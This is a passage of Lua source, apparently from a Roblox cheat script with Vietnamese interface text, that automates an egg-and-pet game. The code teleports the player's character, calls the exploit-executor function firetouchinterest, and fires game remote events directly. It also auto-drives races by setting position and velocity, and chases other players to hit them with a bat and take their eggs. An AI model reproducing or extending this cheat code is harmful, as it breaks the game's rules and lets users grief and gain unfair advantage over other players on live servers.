		v.Placed,
		v.Cap,
		v.Waiting,
		#v.Ready,
		v.Bag,
		v.BagCap,
		tbl13.Note
	)
	if tbl13.Reason then
		return str .. "\nĐang chờ: " .. tbl13.Reason
	end
	return str
end

tbl13.Refresh = function()
	local v = tbl13.Plan()
	local v2 = tbl15.Plan(tbl15.Manual())
	local ui = tbl13.Ui

	pcall(function()
		if ui.Paragraph then
			ui.Paragraph.SetDesc(tbl13.Status())
		end

		if ui.Place and tbl.AutoPlace and tbl2.Job ~= "Home" then
			ui.Place.Status(tbl13.Reason or v.Placed .. "/" .. v.Cap)
		end

		if ui.Hatch and tbl.AutoHatch and tbl2.Job ~= "Home" then
			ui.Hatch.Status(tbl13.Reason or #v.Ready .. " sẵn nở")
		end

		if tbl14.Ui.Fuse then
			tbl14.Ui.Fuse.SetDesc(tbl14.FuseNote .. "\n" .. tbl14.EquipNote)
		end

		if tbl15.Ui.Preview then
			local setDesc = tbl15.Ui.Preview.SetDesc
			local n = #v2.Pets
			local n2 = #v2.Eggs
			local note = tbl15.Note
			local str

			if tbl15.GameNote then
				str = "\n" .. tbl15.GameNote
			else
				str = ""
			end

			setDesc("Sẽ bán " .. n .. " thú, " .. n2 .. " trứng\n" .. note .. str)
		end

		if tbl16.Ui.Stats then
			tbl16.Ui.Stats.SetDesc(tbl16.Stats())
		end

		if tbl16.Ui.Notes then
			tbl16.Ui.Notes.SetDesc(tbl16.NoteText())
		end
	end)
end

tbl2.JobKeys = tbl2.JobKeys or {}
tbl2.JobKeys.AutoPlace = "Home"
tbl2.JobKeys.AutoHatch = "Home"
tbl2.JobKeys.AutoMutation = "Home"
table.insert(tbl2.Jobs, { Name = "Home", Priority = 55, Ready = tbl13.Wants, Run = tbl13.Trip })

table.insert(tbl2.Chores, {
	Name = "Sell",
	Interval = 3,
	Ready = function()
		return tbl.AutoSellPets or tbl.AutoSellEggs or tbl.SellWhenFull
	end,
	Run = tbl15.Auto,
})

table.insert(tbl2.IdleNotes, function()
	if not tbl.AutoPlace and not tbl.AutoHatch and not tbl.AutoMutation then
		return nil
	end

	if tbl13.Reason then
		return "Nhà: " .. tbl13.Reason
	end
	return nil
end)

table.insert(tbl2.IdleNotes, function()
	if not tbl.SellWhenFull then
		return nil
	end

	if not tbl15.Stuck then
		return nil
	end

	if tbl15.Full() then
		return "Túi trứng đầy, mọi trứng đều được giữ lại"
	end
	return nil
end)

table.insert(tbl2.Chores, {
	Name = "EquipBest",
	Interval = 5,
	Ready = function()
		return tbl.AutoEquipBest
	end,
	Run = tbl14.EquipBest,
})

table.insert(tbl2.Chores, {
	Name = "Favorite",
	Interval = 6,
	Ready = function()
		return tbl.AutoFavorite
	end,
	Run = tbl14.Favorite,
})

table.insert(tbl2.Chores, {
	Name = "Fuse",
	Interval = 1.5,
	Ready = function()
		local autoFuse = tbl.AutoFuse

		if autoFuse then
			local fuseWait = tbl14.FuseWait
			autoFuse = os.clock() >= fuseWait
		end

		return autoFuse
	end,
	Run = tbl14.Fuse,
})

table.insert(tbl2.Chores, {
	Name = "Collect",
	Interval = 300,
	Ready = function()
		return tbl.AutoCollect
	end,
	Run = tbl16.Collect,
})

table.insert(tbl2.Chores, {
	Name = "Base",
	Interval = 60,
	Ready = function()
		return tbl.AutoBase
	end,
	Run = tbl16.Base,
})

table.insert(tbl2.Chores, {
	Name = "TreadmillTier",
	Interval = 90,
	Ready = function()
		return tbl.AutoTreadmillTier
	end,
	Run = tbl16.Treadmill,
})

table.insert(tbl2.Chores, {
	Name = "Trail",
	Interval = 90,
	Ready = function()
		return tbl.AutoTrail
	end,
	Run = tbl16.Trail,
})

table.insert(tbl2.Chores, {
	Name = "Index",
	Interval = 30,
	Ready = function()
		return tbl.AutoIndex
	end,
	Run = tbl16.Index,
})

table.insert(tbl2.Chores, {
	Name = "Limited",
	Interval = 600,
	Ready = function()
		return tbl.AutoLimited
	end,
	Run = tbl16.LimitedClaim,
})

table.insert(tbl2.Chores, {
	Name = "Group",
	Interval = 300,
	Ready = function()
		return tbl.AutoGroup
	end,
	Run = tbl16.Group,
})

table.insert(tbl2.Chores, {
	Name = "Mastery",
	Interval = 15,
	Ready = function()
		return tbl.AutoBossMastery
	end,
	Run = tbl16.Mastery,
})

table.insert(tbl2.Chores, {
	Name = "BossShop",
	Interval = 20,
	Ready = function()
		return tbl.AutoBossShop and #tbl.BossShopItems > 0
	end,
	Run = tbl16.BossShop,
})

table.insert(tbl2.Chores, {
	Name = "Luck",
	Interval = 30,
	Ready = function()
		return true
	end,
	Run = tbl16.FetchLuck,
})

table.insert(tbl2.Chores, {
	Name = "FarmNotes",
	Interval = 1.5,
	Ready = function()
		return tbl13.Ui.Paragraph ~= nil
	end,
	Run = tbl13.Refresh,
})

tbl14.RarityList = function()
	local rarityNames

	if tbl4.RarityNames then
		if #tbl4.RarityNames > 0 then
			rarityNames = tbl4.RarityNames or tbl14.Rarities
		else
			rarityNames = tbl14.Rarities
			return rarityNames
		end
	else
		rarityNames = tbl14.Rarities
		return rarityNames
	end

	return rarityNames
end

tbl25.After.AutoPlace = function()
	tbl13.RetryAt = 0
	tbl13.Cached = nil
end

tbl25.After.AutoHatch = tbl25.After.AutoPlace
tbl25.After.AutoMutation = tbl25.After.AutoPlace
tbl.AutoEvents = false
tbl.AutoRace = false
tbl.AutoHollow = false
tbl.RaceSpeed = 400
tbl.RaceItems = true
tbl.RaceDodge = true
tbl.RaceClaim = true
tbl.RedLightStop = true
tbl.AutoRedLightEgg = false
tbl.AutoShootingStar = false
tbl.AutoCaptureEgg = false
tbl.AutoTrexRun = false
tbl.AutoMonsterEvent = false
tbl.CaptureChaseSpeed = 350
tbl.CapturePatrolB = "Light Dark"
tbl.EventInstant = false
tbl.SafetyDefaultsRevision = 1
tbl.EventDashStep = 500
tbl.CaptureMug = true
tbl.CaptureHoldHeight = 45
tbl.AutoMech = false
tbl.MechShield = true
tbl.AutoLab = false
tbl.LabReroll = false
tbl.StealLabEggs = false
tbl.AutoButterfly = false
tbl.ButterflyTiers = { "Green", "Blue", "Purple", "Golden" }
tbl.ButterflyTradeUp = false
tbl.ButterflyEssence = false
tbl.AutoGreatBloom = false
tbl.AutoIncubator = false
tbl.IncubatorFullCharge = true
tbl.AutoWisp = false
tbl.AutoWarsShoot = false
tbl.WarsEquip = true
tbl.AutoLightDark = false
tbl.AutoSammy = false
tbl.AutoBeanstalk = false
tbl.AutoBreakTheChains = false
tbl.AutoUFO = false
tbl.AutoUFOTrade = false
tbl2.JobKeys = tbl2.JobKeys or {}
tbl2.SwapVetoes = tbl2.SwapVetoes or {}
tbl17.Running = {}
tbl17.Notes = {}
tbl17.Shown = {}
tbl17.Text = {}
tbl17.Alerts = {}
tbl17.Swings = 0
tbl17.Swappy = {}
tbl17.Mine = {}
tbl17.Star = {}

tbl17.Capture = {
	Grabs = 0,
	Held = 0,
	SeenAt = 0,
	Zones = {
		"Forest",
		"Lake",
		"Desert",
		"Jungle",
		"Snow",
		"Volcano",
		"Abyss Ocean",
		"Prehistoric",
		"Cosmic",
		"Cherry Blossom",
		"Titan Temple",
		"Light Dark",
		"Enchanted Forest",
	},
}

tbl17.Mech = {
	Hazards = {},
	Muted = {},
	Done = { Defeated = true, Final = true, Ended = true, Won = true },
	SwungAt = 0,
}

tbl17.Lab = { Keep = {}, Missing = {}, Traded = 0 }

tbl17.Butterfly = {
	Flights = {},
	Skip = {},
	Caught = 0,
	SwungAt = 0,
	Tiers = { "Green", "Blue", "Purple", "Golden" },
}

tbl17.Sakura = { Skip = {}, Mutated = 0 }
tbl17.Wisp = {}
tbl17.Wars = { Shot = 50000, Cooldown = 1.2 }
tbl17.Sweep = { Skip = {} }
tbl17.Chains = { Lane = 2, Next = 1, Fired = 0, Missed = 0, Verified = 0, Cheered = 0 }
tbl17.UFO = { State = {}, Zone = 1, Seen = {}, Base = { Straight = 5, Elbow = 3, Cross = 15 } }

tbl17.Want = function(arg)
	return tbl[arg] == true or tbl.AutoEvents == true
end

tbl17.Ends = function(arg)
	local v = tbl17.Running[arg]

	if type(v) ~= "number" then
		return nil
	end

	if v <= Workspace:GetServerTimeNow() then
		return nil
	end
	return v
end

tbl17.Admin = function(arg)
	return Workspace:GetAttribute("Event_" .. arg) == true or tbl17.Ends(arg) ~= nil
end

tbl17.Left = function(arg)
	if type(arg) ~= "number" then
		return ""
	end

	local n = math.max(math.floor(arg - Workspace:GetServerTimeNow()), 0)
	return string.format(" • %d:%02d", math.floor(n / 60), n % 60)
end

tbl17.Status = function(arg, arg2)
	tbl17.Notes[arg] = { Text = arg2, At = os.clock() }
	tbl2.Say(arg2)
	tbl2.Island(arg, arg2, "Events")
end

tbl17.Alert = function(arg, arg2)
	table.insert(tbl17.Alerts, { arg, arg2 })
end

tbl17.Rest = {}

tbl17.Pause = function(arg, arg2)
	local job = tbl2.Job

	if job then
		if not tbl17.Mine[job] then
			return
		end

		tbl17.Rest[job] = { Until = os.clock() + arg, Text = arg2 }
		return
	end
end

tbl17.Resting = function(arg)
	local v = tbl17.Rest[arg]
	return v ~= nil and v.Until > os.clock()
end

tbl17.Cleanup = function()
	tbl17.Mech.Push = nil
	tbl7.Cancel()
end

tbl17.Isolated = function(arg, arg2, arg3)
	return function()
		local flag = false

		local thread = task.spawn(function()
			local ok, result = pcall(arg)

			if not ok then
				tbl2.Log("ERROR", "Events " .. arg2 .. ": " .. tostring(result))
				tbl17.Rest[arg2] = { Until = os.clock() + 3, Text = arg2 .. ": lỗi, thử lại sau 3 giây" }
			end

			flag = true
		end)

		local now = os.clock()

		while not flag do
			if os.clock() - now < arg3 then
				task.wait(0.05)
				continue
			end
			break
		end

		if flag then
			return
		end
		pcall(task.cancel, thread)
		tbl17.Cleanup()
		tbl2.Log("WARN", "Events " .. arg2 .. ": quá " .. arg3 .. " giây, đã dừng")
	end
end

tbl17.Add = function(arg, arg2, arg3, arg4, arg5, arg6)
	table.insert(tbl2.Jobs, {
		Name = arg,
		Priority = arg2,
		Run = tbl17.Isolated(arg5, arg, 70),
		Ready = function()
			if tbl17.Resting(arg) then
				return false
			end
			return arg4()
		end,
	})

	local jobKeys = tbl2.JobKeys
	local v = tbl2.JobKeys[arg3]
	local v2, v3

	if v then
		v2 = jobKeys
		v3 = v
	else
		v2 = jobKeys
		v3 = arg
	end

	v2[arg3] = v3
	tbl17.Mine[arg] = true
	tbl17.Swappy[arg] = arg6 == true
end

tbl17.Chore = function(arg, arg2, arg3, arg4)
	table.insert(tbl2.Chores, { Name = arg, Interval = arg2, Ready = arg3, Run = tbl17.Isolated(arg4, arg, 30) })
end

table.insert(tbl2.IdleNotes, function()
	for _, v in pairs(tbl17.Rest) do
		if v.Until > os.clock() and v.Text then
			return v.Text
		end
	end

	return nil
end)

tbl17.Prepare = function()
	if not tbl6.Alive() then
		return false
	end

	local v = tbl6.Root()

	if v.Anchored and v ~= tbl17.Frozen then
		tbl3.Invoke("RF/Treadmill/AskDoff", 3)
		task.wait(0.3)
	end

	local v2 = tbl6.Root()
	local flag = v2 ~= nil
	local flag2

	if flag then
		local anchored = v2.Anchored
		local flag3 = not anchored

		if anchored then
			flag2 = v2 == tbl17.Frozen
		else
			flag2 = flag3
		end
	else
		flag2 = flag
	end

	return flag2
end

tbl17.Real = function()
	if tbl11.Carrying then
		return
	end

	if tbl7.Swapped() then
		tbl7.Restore()
		task.wait(0.3)
		return
	end
end

tbl17.Spot = function(arg)
	if arg:IsA("BasePart") then
		return arg.Position
	end

	if arg:IsA("Model") then
		return arg:GetPivot().Position
	end

	if arg:IsA("Attachment") then
		return arg.WorldPosition
	end
	return nil
end

tbl17.Tool = function(arg)
	local localPlayer = Players.LocalPlayer

	for _, v3 in ipairs({ localPlayer.Character, localPlayer:FindFirstChildOfClass("Backpack") }) do
		local v4 = ipairs
		local v5, children, v6, v7, v8, v9

		if v3 then
			v5 = v4

			children = v3:GetChildren()
		else
			v5 = v4
			children = v3
		end

		children = children or {}
		local v10, v11, v12 = v5(children)

		for _, v13 in v10, v11, v12 do
			if v13:IsA("Tool") and arg(v13) then
				return v13
			end
		end
	end

	return nil
end

tbl17.IsBat = function(arg)
	return arg:GetAttribute("IsBat") == true
end

tbl17.Equip = function(arg)
	local v = tbl6.Humanoid()

	if not v then
		return false
	end

	if arg.Parent == tbl6.Character() then
		return true
	end
	v:EquipTool(arg)
	tbl17.EquippedAt = os.clock()
	return false
end

tbl17.Reach = function(arg)
	local Gears = tbl4.Require("Data.Gears")

	if Gears then
		local directory = Gears.Directory

		if directory then
			Gears = Gears.Directory[tostring(arg:GetAttribute("GearName") or "")]
		else
			Gears = directory
		end
	end

	local n

	if Gears then
		if Gears.BatControllerData then
			n = tonumber(Gears.BatControllerData.RangeBonus) or 0
		else
			n = 0
			return 12 + n
		end
	else
		n = 0
		return 12 + n
	end

	return 12 + n
end

tbl17.Swing = function(arg)
	local v = tbl17.Tool(tbl17.IsBat)

	if not v then
		return false
	end

	if not tbl17.Equip(v) then
		return false
	end

	if os.clock() - (tbl17.EquippedAt or 0) < 0.4 then
		return false
	end

	if os.clock() - (tbl17.SwungAt or 0) < 1.2 then
		return false
	end

	if v:GetAttribute("CooldownActive") == true then
		return false
	end
	tbl17.SwungAt = os.clock()
	tbl17.Swings = tbl17.Swings + 1
	pcall(v.Activate, v)
	tbl3.Fire(
		"RE/BatSwing/Trigger",
		arg,
		Players.LocalPlayer.UserId .. ":" .. tbl17.Swings .. ":" .. math.floor(Workspace:GetServerTimeNow() * 1000)
	)
	return true
end

tbl17.Egg = function(arg)
	local EggState = tbl4.Require("Client.EggState")

	local ok, result = pcall(function()
		return EggState.ReadFieldEgg(arg)
	end)

	local v

	if ok then
		v = result

		if type(v) == "table" then
			v = v or nil
		else
			v = nil
			return v
		end
	else
		v = nil
		return v
	end

	return v
end

tbl17.Eggs = function()
	local EggState = tbl4.Require("Client.EggState")

	local ok, result = pcall(function()
		return EggState.ReadFieldEggs()
	end)

	local records

	if ok then
		local v = result

		if type(v) ~= "table" then
			records = {}
			return records
		end

		if type(v.Records) == "table" then
			records = v.Records or {}
		else
			records = {}
			return records
		end
	else
		records = {}
		return records
	end

	return records
end

tbl17.EggAt = function(arg)
	local v = Workspace:FindFirstChild(tostring(arg.Uid))

	if v and v:IsA("Model") then
		return v:GetPivot().Position
	end

	local bottomCFrame = arg.BottomCFrame or arg.BoundsCFrame
	local position

	if typeof(bottomCFrame) == "CFrame" then
		position = bottomCFrame.Position or nil
	else
		position = nil
		return position
	end

	return position
end

tbl17.Carrier = function(arg)
	local num = tbl17.Egg(arg)
	num = num and tonumber(num.CarrierUserId)

	if not num then
		return nil
	end

	if num <= 0 then
		return nil
	end
	return num
end

tbl17.Grab = function(arg, arg2)
	local EggState = tbl4.Require("Client.EggState")
	local AreaEggSlotIdentity = tbl4.Require("Shared.Util.AreaEggSlotIdentity")
	local now = os.clock()

	while os.clock() - now < arg2 do
		local v = tbl17.Egg(arg)
		if not v then
			return false
		end
		local n = tonumber(v.CarrierUserId) or 0
		if n == Players.LocalPlayer.UserId then
			return true
		end

		if n > 0 then
			return false
		end
		local v2 = tbl17.EggAt(v)

		if not v2 then
			return false
		end

		if not tbl7.Paused() then
			tbl7.HoldAt(CFrame.new(v2 + Vector3.new(0, 3, 0)), 0.05)
		end

		task.spawn(pcall, function()
			local v3

			if AreaEggSlotIdentity then
				if AreaEggSlotIdentity.LooksLikeFirstAreaUid(arg) then
					v3 = AreaEggSlotIdentity.SlotKey(v.AreaId, v.NestId) or nil
				else
					v3 = nil
					EggState.CarryFieldEgg(arg, v3)
					return
				end
			else
				v3 = nil
				EggState.CarryFieldEgg(arg, v3)
				return
			end

			EggState.CarryFieldEgg(arg, v3)
		end)

		task.wait(0.15)
		continue
	end

	local userId = Players.LocalPlayer.UserId
	return tbl17.Carrier(arg) == userId
end

tbl17.Deliver = function(arg, arg2)
	tbl17.Real()
	tbl17.Status(arg2, "Đang mang trứng về khu an toàn")
	local v = tbl6.Root()

	if not v then
		return false
	end

	local n = 0
	local flag = false

	local v2 = tbl7.GoTo(tbl7.Home(v.Position.Z), tbl6.WalkSpeed() * 0.95, {
		Budget = 40,
		Slack = 4,
		Abort = function()
			if os.clock() - n > 0.3 then
				n = os.clock()
				local userId = Players.LocalPlayer.UserId
				flag = tbl17.Carrier(arg) ~= userId
			end

			local flag2 = flag

			if not flag2 then
				local running = tbl2.Running
				local flag3 = not running

				if running then
					flag2 = not tbl17.Want(arg2)
				else
					flag2 = flag3
				end
			end

			return flag2
		end,
	})

	if v2 == "arrived" then
		local now = os.clock()

		while true do
			local userId = Players.LocalPlayer.UserId

			if tbl17.Carrier(arg) ~= userId then
				break
			end

			if os.clock() - now < 3 then
				task.wait(0.2)
				continue
			end
			break
		end

		local userId = Players.LocalPlayer.UserId
		if tbl17.Carrier(arg) == userId then
			tbl17.Status(arg2, "Chưa giao được trứng, thử lại")
			return false
		end
		tbl2.Count("Delivered")
		tbl17.Status(arg2, "Đã giao trứng sự kiện")
		return true
	end

	local v3 = v2
	local status = tbl17.Status
	local v4, str

	if flag then
		v4 = status
		str = "Mất trứng giữa đường"
	elseif v3 == "abort" then
		v4 = status
		str = "Đã tắt, dừng mang trứng"
	else
		local str2 = "Không về kịp (" .. tostring(v3) .. "), thử lại"
		v4 = status
		str = str2
	end

	v4(arg2, str)
	return false
end

tbl17.Pulls = {}

tbl17.Fast = function(arg)
	local flag = tbl.EventInstant == true

	if flag then
		flag = (tbl17.Pulls[arg] or 0) < 2
	end

	return flag
end

tbl17.Pulled = function(arg, arg2)
	tbl17.Pulls[arg] = (tbl17.Pulls[arg] or 0) + 1
	tbl2.Log("WARN", arg2 .. ": trứng bị kéo về chỗ khác (" .. tbl17.Pulls[arg] .. "/2)")
	if tbl17.Pulls[arg] < 2 then
		return
	end
	tbl17.Alert(arg2, "Trứng bị kéo về 2 lần, đã đổi sang cách chạy bộ")
end

tbl17.Dash = function(arg, arg2, arg3)
	local now = os.clock()

	while os.clock() - now < arg2 do
		local v = tbl6.Root()

		if not v then
			return false
		end

		if arg3 and arg3() then
			return false
		end

		if tbl7.Paused() then
			task.wait(0.05)
			continue
		end

		if not tbl7.Swapped() then
			tbl7.Swap()
		end

		local position = v.Position
		local n = arg - position
		if n.Magnitude < 6 then
			return true
		end
		tbl7.HoldAt(
			CFrame.new(
				position + n.Unit * math.min(n.Magnitude, math.clamp(tonumber(tbl.EventDashStep) or 500, 50, 650))
			),
			0.1
		)
		continue
	end

	return false
end

tbl17.DashHome = function(arg, arg2, arg3)
	local v = tbl6.Root()

	if not v then
		return false
	end

	local v2, v3 = tbl7.Line()
	local vector = Vector3.new(v2 + 48, v3, tbl7.Lane(v.Position.Z))
	local flag = false
	tbl17.Status(arg2, "Dịch chuyển về vạch")

	tbl17.Dash(vector, 15, function()
		local userId = Players.LocalPlayer.UserId
		flag = tbl17.Carrier(arg) ~= userId
		return flag or not tbl17.Want(arg2)
	end)

	if not flag then
		return tbl17.Deliver(arg, arg2)
	end

	local v4 = tbl17.Egg(arg)
	v4 = v4 and tbl17.EggAt(v4)
	local v5 = tbl6.Root()

	if v4 and v5 and (v4 - v5.Position).Magnitude > 150 then
		tbl17.Pulled(arg3, arg3)
	end

	tbl17.Status(arg2, "Mất trứng giữa đường")
	return false
end

tbl17.Chase = function(arg, arg2, arg3, arg4)
	local now = os.clock()
	local n = math.max(tbl6.WalkSpeed() * 1.2, 40)

	while os.clock() - now < arg2 do
		if arg3() then
			local character = arg.Character
			local humanoidRootPart = character and character:FindFirstChild("HumanoidRootPart")
			local v = tbl6.Root()
			local v2 = tbl17.Tool(tbl17.IsBat)

			if not humanoidRootPart then
				return
			end

			local v3 = v
			local v4 = v2
			local v5 = v3

			if not v5 then
				return
			end

			if v4 then
				local v6 = tbl17.Reach(v4)
				local n2 = humanoidRootPart.Position + humanoidRootPart.AssemblyLinearVelocity * 0.2
				tbl17.Status(arg4, "Đang đuổi " .. arg.DisplayName)
				local v7

				if (n2 - v5.Position).Magnitude > v6 then
					local v8 = v6

					tbl7.GoTo(n2, n, {
						Budget = 0.6,
						Slack = math.max(v8 - 3, 3),
						Abort = function()
							return not arg3()
						end,
					})

					v7 = v8
				else
					v7 = v6
				end

				local v8 = tbl6.Root()
				local flag = (tonumber(arg:GetAttribute("RagdollEndTime")) or 0) > Workspace:GetServerTimeNow()

				if
					v8
					and not flag
					and (humanoidRootPart.Position - v8.Position).Magnitude <= v7 + 2
					and tbl17.Swing(arg)
				then
					tbl17.Status(arg4, "Đã đánh trúng " .. arg.DisplayName)
				end

				task.wait(0.05)
				continue
			end

			tbl17.Status(arg4, "Cần một cây gậy để cướp lại trứng")
			tbl17.Pause(20, "Sự kiện: cần gậy để cướp trứng")
			return
		end

		break
	end
end

tbl17.Reach3D = function(arg, arg2)
	local v = tbl6.Root()

	if not v then
		return false
	end

	if arg.Y - (tbl6.Ground(arg) or arg.Y) < 8 then
		return tbl7.GoTo(arg, math.max(tbl6.WalkSpeed() * 1.2, 40), { Slack = 3, Budget = arg2 }) == "arrived"
	end
	return tbl7.Hop(tbl7.Path(v.Position, arg, 60), 0.08) == "arrived"
end

tbl18.Racing = function()
	return type(Players.LocalPlayer:GetAttribute("RaceId")) == "string"
end

tbl18.Driving = function()
	return tbl18.Racing() and type(Players.LocalPlayer:GetAttribute("RaceFinishPlace")) ~= "number"
end

tbl18.Open = function()
	local attribute = Workspace:GetAttribute("RaceRallyJoinEndsAt")
	return type(attribute) == "number" and Workspace:GetServerTimeNow() < attribute - 2
end

tbl18.HollowOpen = function()
	local attribute = Workspace:GetAttribute("TheHollowJoinEndsAt")
	local flag = tbl18.HollowOn ~= false
	local flag2

	if flag then
		flag2 = type(attribute) == "number" and Workspace:GetServerTimeNow() < attribute - 1
	else
		flag2 = flag
	end

	return flag2
end

tbl18.Eligible = function()
	local n = tonumber(tbl4.Flag("RaceRallyFlags", "SpeedPowerRequirement", 0)) or 0
	return (tonumber(tbl5.Get().SpeedPower) or 0) >= n
end

tbl18.Build = function(arg, arg2, arg3)
	if arg2.Name ~= arg3 then
		return nil
	end

	local attachmentTrack = arg2:FindFirstChild("AttachmentTrack")

	if not attachmentTrack then
		return nil
	end

	local ok, result = pcall(arg.new, attachmentTrack)
	local v

	if ok then
		v = result or nil
	else
		v = nil
		return v
	end

	return v
end

tbl18.Track = function(pathFor)
	if tbl18.PathFor == pathFor and tbl18.Path then
		if not tbl18.Heats then
			return tbl18.Path
		end

		if tbl18.Heats.Parent then
			return tbl18.Path
		end
	end

	local RaceTrackPath = tbl4.Require("Shared.Modules.RaceTrackPath")

	if not RaceTrackPath then
		return nil
	end

	for _, v in ipairs(CollectionService:GetTagged("RaceTrack")) do
		local v2 = tbl18.Build(RaceTrackPath, v, pathFor)

		if v2 then
			tbl18.PathFor = pathFor
			tbl18.Path = v2
			tbl18.Heats = v:FindFirstChild("RaceHeats")
			tbl18.RailAt = nil
			return v2
		end
	end

	return nil
end

tbl18.Traps = { Egg = true, Splat = true, Spike = true, Drilla = true, Cube = true }

tbl18.Hazard = function(arg)
	if arg.Name == "KrakenMark" and arg:IsA("BasePart") then
		return arg.Position, arg.Size.Y / 2 + 4
	end

	if not tbl18.Traps[arg.Name] then
		return nil
	end

	if not arg:IsA("Model") then
		return nil
	end

	local ok, result = pcall(arg.GetPivot, arg)

	if not ok then
		return nil
	end

	local v = result
	local extentsSize = arg:GetExtentsSize()
	return v.Position, math.max(extentsSize.X, extentsSize.Z) / 2 + 6
end

tbl18.Clear = function(arg, arg2, arg3)
	local v, v2 = tbl18.Hazard(arg)

	if not v then
		return nil
	end

	local v3 = v
	local v4 = v2
	local n = v3 - arg2.Position
	if math.abs(n:Dot(arg2.UpVector)) > 40 then
		return nil
	end
	local v5 = n:Dot(arg2.LookVector)
	if v5 < -10 then
		return nil
	end

	if v5 > 120 then
		return nil
	end
	local v6 = n:Dot(arg2.RightVector)
	if math.abs(v6 - arg3) > v4 then
		return nil
	end
	local n2

	if v6 > 0 then
		n2 = v6 - v4 * 1.3
	else
		n2 = v6 + v4 * 1.3
	end

	return n2
end

tbl18.Shift = function(D, M)
	local a, j, Y = Workspace.CurrentCamera, Workspace:FindFirstChild("RacePowerUpFX"), ipairs
	local V, N = a and a:GetChildren() or {}, 0
	for o, o in Y(V) do
		N = tbl18.Clear(o, D, M) or N
	end
	a, Y = ipairs, j and j:GetDescendants() or {}
	for V, V in a(Y) do
		N = tbl18.Clear(V, D, M) or N
	end
	return N
end
tbl18.Rail = function(D)
	local Y = Players.LocalPlayer
	local V, N = Y:GetAttribute("RaceId"), tbl6.Root()
	if type(V) ~= "string" then
		return "wait"
	elseif N then
	else
		return "wait"
	end
	local S = tbl18.Track(V)
	if not S then
		return "track"
	end
	V = Y:GetAttribute("RaceHeat")
	Y = tbl18.Heats and V ~= nil and tbl18.Heats:FindFirstChild(tostring(V))
	local o, E = Y and (Y:GetAttribute("RaceGoAt"))
	if o then
		E = o
	else
		V = tbl18.Heats
		E = if V then not V else 0
	end
	if Y and Y:GetAttribute("RacePhase") == "Results" then
		tbl18.RailAt = nil
		return "done"
	end
	if type(E) ~= "number" then
		tbl18.RailAt = nil
		return "start"
	elseif Workspace:GetServerTimeNow() < E then
		tbl18.RailAt = nil
		return "start"
	end
	if not tbl18.RailAt then
		tbl18.RailAt = S:Project(N.Position, S.Length / 2, S.Length / 2, S.Length / 2)
		tbl18.Lateral = 0
		V = S:FrameAt(tbl18.RailAt)
		tbl18.Height = math.clamp((N.Position - V.Position):Dot(V.UpVector), 1, 8)
	end
	V = math.clamp(tonumber(tbl.RaceSpeed) or 400, 135, 400)
	tbl18.RailAt = tbl18.RailAt + V * math.min(D, 0.05)
	E = S:FrameAt(tbl18.RailAt)
	o = tbl.RaceDodge and tbl18.Shift(E, tbl18.Lateral) or 0
	tbl18.Lateral = tbl18.Lateral + (o - tbl18.Lateral) * math.min(D * 8, 1)
	D = E.Position + E.UpVector * tbl18.Height + E.RightVector * tbl18.Lateral
	N.CFrame = CFrame.lookAt(D, D + E.LookVector, E.UpVector)
	N.AssemblyLinearVelocity = E.LookVector * V
	N.AssemblyAngularVelocity = Vector3.new(0.0, 0.0, 0.0)
	return "drive"
end

tbl18.Item = function()
	if tbl.RaceItems then
		local localPlayer = Players.LocalPlayer
		local attribute = localPlayer:GetAttribute("RacePowerUp")

		if type(attribute) == "string" then
			if attribute == "" then
				tbl18.ItemSeen = nil
				return
			end
			local serverTimeNow = Workspace:GetServerTimeNow()
			if (tonumber(localPlayer:GetAttribute("RacePowerUpRollEndsAt")) or 0) > serverTimeNow then
				return
			end
			local num = tonumber(localPlayer:GetAttribute("RacePowerUpEffectEndsAt"))
			local v, v2, n

			if num then
				v = attribute
				v2 = serverTimeNow
				n = num
			else
				v = attribute
				v2 = serverTimeNow
				n = 0
			end

			if n > v2 then
				return
			end
			tbl18.ItemSeen = tbl18.ItemSeen or os.clock()
			local itemSeen = tbl18.ItemSeen
			if os.clock() - itemSeen < 0.6 then
				return
			end
			local v3 = tbl6.Root()

			if not v3 then
				return
			end

			tbl18.ItemSeen = nil
			tbl3.Fire("RE/MountRace/PowerUp", "Use", v3.Position, v3.CFrame.LookVector)
			tbl2.Log("INFO", "Race: dùng " .. v)
			return
		end

		tbl18.ItemSeen = nil
		return
	end
end

tbl18.Want = function()
	return tbl17.Want("AutoRace") or tbl17.Want("AutoHollow")
end

tbl18.Drive = function()
	tbl17.Real()
	local D, N, o = os.clock(), Players.LocalPlayer, tbl18.Hollow and "AutoHollow" or "AutoRace"
	while true do
		local S = tbl2.Running and tbl18.Want() and tbl18.Driving()
		if not (S and os.clock() - D < 55) then
			break
		end
		if tbl7.Swapped() then
			tbl17.Real()
		end
		S = tbl18.Rail(RunService.Heartbeat:Wait())
		tbl18.Item()
		if tbl2.Every("RaceSay", 0.5) then
			local a, j = N:GetAttribute("RaceLap"), N:GetAttribute("RacePlace")
			local Y = S == "start" and "Ch\225\187\157 xu\225\186\165t ph\195\161t"
				or S == "track" and "\196\144ang t\195\172m \196\145\198\176\225\187\157ng \196\145ua"
				or string.format(
					"\196\144ang \196\145ua \226\128\162 v\195\178ng %s \226\128\162 h\225\186\161ng %s",
					tostring(a or "-"),
					tostring(j or "-")
				)
			tbl17.Status(o, Y)
			tbl17.Text.Race = Y
		end
	end
	if tbl18.Driving() then
		return
	end
	tbl18.RailAt = nil
	tbl18.Hollow = nil
	D = N:GetAttribute("RaceFinishPlace")
	if type(D) == "number" and tbl18.Reported ~= tostring(tbl18.PathFor) .. D then
		tbl18.Reported = tostring(tbl18.PathFor) .. D
		tbl17.Text.Race = "V\225\187\129 \196\145\195\173ch h\225\186\161ng " .. D
		tbl17.Status(o, "V\225\187\129 \196\145\195\173ch h\225\186\161ng " .. D)
		tbl17.Alert("\196\144ua xe", "V\225\187\129 \196\145\195\173ch h\225\186\161ng " .. D)
	end
end

tbl18.Touch = function(arg, arg2)
	for _, descendant in ipairs(arg:GetDescendants()) do
		if descendant:IsA("BasePart") and descendant.CanTouch then
			pcall(firetouchinterest, arg2, descendant, 0)
			pcall(firetouchinterest, arg2, descendant, 1)
		end
	end
end

tbl18.Round = function()
	return tostring(Workspace:GetAttribute("RaceRallyJoinEndsAt") or "")
end

tbl18.Join = function()
	local world = Workspace:FindFirstChild("World")
	world = world and world:FindFirstChild("RaceRallyPortal")
	local hitbox = world and world:FindFirstChild("Hitbox")
	local v = tbl18.Round()

	if hitbox then
		if tbl18.Eligible() then
			if not tbl17.Prepare() then
				return
			end

			tbl17.Real()
			tbl17.Status("AutoRace", "Đang tới cổng đua")

			tbl7.GoTo(hitbox.Position, nil, {
				Slack = 4,
				Budget = 40,
				Abort = function()
					local v2 = tbl18.Open()
					local flag = not v2
